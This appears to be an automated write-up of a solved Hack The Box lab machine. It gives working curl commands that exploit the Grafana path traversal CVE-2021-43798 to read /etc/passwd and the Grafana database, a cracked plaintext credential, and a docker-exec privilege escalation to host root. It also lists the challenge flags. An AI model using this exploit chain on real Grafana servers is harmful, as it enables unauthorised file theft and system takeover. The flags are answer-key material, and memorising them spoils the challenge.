# Data (HTB machine 673)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T11:38:32Z, IP `10.129.234.47`
- **ArTeX task** 31
- **User flag** `25d8890a0c207557ff14bcf6a63ba0cb` — accepted
- **Root flag** `9432137681939deaa3baa5b057648072` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 63 blobs referencing `10.129.234.47`.
- ArTeX task `31`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Grafana 8.0.0 unauthenticated arbitrary file read (CVE-2021-43798) (finding #58, `path_traversal`)
  - **high** — Sudo docker exec into privileged container yields host root (mount /dev/sda1) (finding #59, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Host: 10.129.234.47 (HTB "Data"), Linux, kernel 5.4.0-1103-aws. (finding #58)
- Service: Grafana v8.0.0 on TCP/3000 (confirmed from /login: Grafana v8.0.0 and "version":"8.0.0"). (finding #58)
- Endpoint: GET /public/plugins/<plugin>/ with traversal segments appended; parameter is the plugin-name path segment plus the trailing arbitrary path. (finding #58)
- Also exposed on the host: OpenSSH 7.6p1 (22/tcp). Ports 80, 8000, 8080, 8443, 9000 closed. (finding #58)
- The version string corresponds to the pre-patch range of CVE-2021-43798 (fixed in the 8.0.7 / 8.1.8 / 8.2.7 / 8.3.1 releases); this instance is unpatched. (finding #58)
- Host: data / 10.129.234.47, Linux 5.4.0-1103-aws (Ubuntu 18.04), SSH on 22/tcp. (finding #59)
- Privilege boundary: sudoers rule for boris → (root) NOPASSWD: <redacted> exec *. (finding #59)
- Docker: snap-packaged docker (snap revision 1125, dockerd --group docker --exec-root=/run/snap.docker), socket /var/run/docker.sock srw-rw---- root:root. (finding #59)
- Container: grafana (<hex omitted>), CapEff=CapBnd=0x3fffffffff, /dev/sda, /dev/sda1, /dev/sda2 exposed. (finding #59)
- Host storage: /dev/sda 6,291,456 KB; /dev/sda1 5,242,880 KB, LABEL="cloudimg-rootfs" TYPE="ext4" (host rootfs); /dev/sda2 1,047,552 KB, TYPE="swap". /dev/sda1 is also bind-mounted rw into the container at /etc/resolv.conf, /etc/hostname, /etc/hosts. (finding #59)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #58 (high, `path_traversal`) — Grafana 8.0.0 unauthenticated arbitrary file read (CVE-2021-43798)**
- **Attack path:** Grafana v8.0.0 on http://10.129.234.47:3000 exposes an unauthenticated path-traversal in its plugin static-file handler (/public/plugins/<plugin>/), allowing any anonymous visitor to read arbitrary files from the host filesystem (CVE-2021-43798). On this host it yielded /etc/passwd and the Grafana SQLite database grafana.db, whose user table contained password hashes that were cracked to the OS credential boris:beautiful1.
- **Reproduction / commands:** (1) Confirm the version is in the vulnerable range: curl -s --noproxy '*' 'http://10.129.234.47:3000/login' | grep -oE 'Grafana v?[0-9]+\.[0-9]+\.[0-9]+ | "version":"[^"]+"' # -> Grafana v8.0.0 / "version":"8.0.0" (2) Read /etc/passwd. The ../ sequences must be preserved on the wire — use curl --path-as-is, otherwise curl normalizes the path before sending and the server answers 302/404: curl -s --noproxy '*' --path-as-is \ … (3) Pull the Grafana database through the same vector: curl -s --noproxy '*' --path-as-is -m 30 \ 'http://10.129.234.47:3000/public/plugins/alertmanager/../../../../../../../../var/lib/grafana/grafana.db' \ file grafana.db # SQLite 3.x database, 598016 bytes (4) Extract the user records: sqlite3 grafana.db "select login,password,salt,is_admin from user;"

**Finding #59 (high, `privilege_escalation`) — Sudo docker exec into privileged container yields host root (mount /dev/sda1)**
- **Attack path:** The local user boris on HTB host data (10.129.234.47, Ubuntu 18.04, kernel 5.4.0-1103-aws) is granted passwordless sudo for the wildcard command /snap/bin/docker exec *. Because the only running container (grafana, id <hex omitted>) is effectively privileged — CapEff=CapBnd=0000003fffffffff, i.e. full capability set including CAP_SYS_ADMIN, with host block devices /dev/sda* present — boris can enter it as root and mount the host root filesystem /dev/sda1, reading the root-only flag /root/root.txt and reaching full host root.
- **Reproduction / commands:** (1) Log in over SSH as the unprivileged user (credential obtained via the Grafana DB disclosure in finding 58): ssh boris@10.129.234.47 (password beautiful1). (2) Confirm the context and the delegation: id; sudo -l Expected: uid=1001(boris) … and (root) NOPASSWD: <redacted> exec *. (3) Enter the existing container as root: <redacted>: uid=0(root) gid=0(root) groups=0(root),1(bin),…. (4) Confirm the container is privileged and sees the host disks: sudo /snap/bin/docker exec -u root grafana /bin/sh -c \ 'grep -E "Cap(Eff | Bnd)" /proc/self/status; cat /proc/partitions; blkid /dev/sda1' Expected: CapEff: 0000003fffffffff, sda1 present, TYPE="ext4".

### Privilege escalation

- **Finding #58 (high) — Grafana 8.0.0 unauthenticated arbitrary file read (CVE-2021-43798):** Grafana v8.0.0 on http://10.129.234.47:3000 exposes an unauthenticated path-traversal in its plugin static-file handler (/public/plugins/<plugin>/), allowing any anonymous visitor to read arbitrary files from the host filesystem (CVE-2021-43798). On this host it yielded /etc/passwd and the Grafana SQLite database grafana.db, whose user table contained password hashes that were cracked to the OS credential boris:beautiful1.
- **Finding #59 (high) — Sudo docker exec into privileged container yields host root (mount /dev/sda1):** The local user boris on HTB host data (10.129.234.47, Ubuntu 18.04, kernel 5.4.0-1103-aws) is granted passwordless sudo for the wildcard command /snap/bin/docker exec *. Because the only running container (grafana, id <hex omitted>) is effectively privileged — CapEff=CapBnd=0000003fffffffff, i.e. full capability set including CAP_SYS_ADMIN, with host block devices /dev/sda* present — boris can enter it as root and mount the host root filesystem /dev/sda1, reading the …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 673).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=31` has status `done`, completed `2026-11-26T11:47:07.003032+00:00`.
- Findings recorded for this task: 2 (finding IDs #58, #59).
- Measured impact recorded in finding reports: #58: Arbitrary files read live, unauthenticated: 2 distinct absolute paths (/etc/passwd, /var/lib/grafana/grafana.db), 598,016 bytes of database exfiltrated (validated as SQLite 3.x database). Plugin-path probe: of 4 installed-plugin guesses sent in one loop, 2 returned the target … | #59: Basis: executed live against 10.129.234.47 on 2026-11-26. 2 of 3 docker exec targets behaved as expected: exec grafana id returned uid=472(grafana), exec -u root grafana id returned uid=0(root); the third, exec data id, failed with No such container: data. So the reachable …

### Source references

- Queue entry: `notes/queue.json` (id 673, slug `data-673`, state `solved`, retired `true`).
- Task record: `data/tasks/31/` (9 files; task name `HTB Data (10.129.234.47)`).
- Local ARTEX task DB findings: #58, #59.
- Captured transcripts: `data/transcripts/conv-59.jsonl`, `data/transcripts/conv-60.jsonl`, `data/transcripts/exp31-planner.jsonl`, `data/transcripts/exp31-worker-i420.jsonl`, `data/transcripts/exp31-worker-i426.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 63 blobs referencing `10.129.234.47`.
- Historical ARTEX run log: `.work/logs/box-673.log` (main checkout).
